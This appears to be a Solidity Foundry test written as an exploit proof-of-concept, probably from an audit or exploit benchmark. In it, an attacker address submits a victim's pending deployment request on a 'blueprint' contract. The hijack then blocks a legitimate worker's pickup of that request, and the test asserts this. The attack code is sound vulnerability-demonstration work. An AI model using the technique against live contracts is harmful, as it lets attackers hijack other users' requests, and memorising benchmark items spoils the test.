// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77A);
        _attacker(attacker);

        (bytes32 pid1, bytes32 req1, bytes32 pid2, bytes32 req2) = _setupRequests();

        _probePickup(address(0x1001), pid1, req1, true);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        _probePickup(address(0x1002), pid2, req2, false);
    }

    function _setupRequests()
        private
        returns (bytes32 pid1, bytes32 req1, bytes32 pid2, bytes32 req2)
    {
        address victim = address(0xBEEF);
        pid1 = bytes32(uint256(1));
        pid2 = bytes32(uint256(2));

        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal1", "server1");
        req1 = blueprint.getLatestDeploymentRequestID(victim);

        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal2", "server2");
        req2 = blueprint.getLatestDeploymentRequestID(victim);
    }

    function _probePickup(address worker, bytes32 pid, bytes32 req, bool expected) private {
        vm.startPrank(worker);
        bool ok = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        vm.stopPrank();

        assertEq(
            ok,
            expected,
            expected ? "legitimate pickup failed before attack" : "legitimate pickup succeeded after attacker stole request"
        );
    }
}
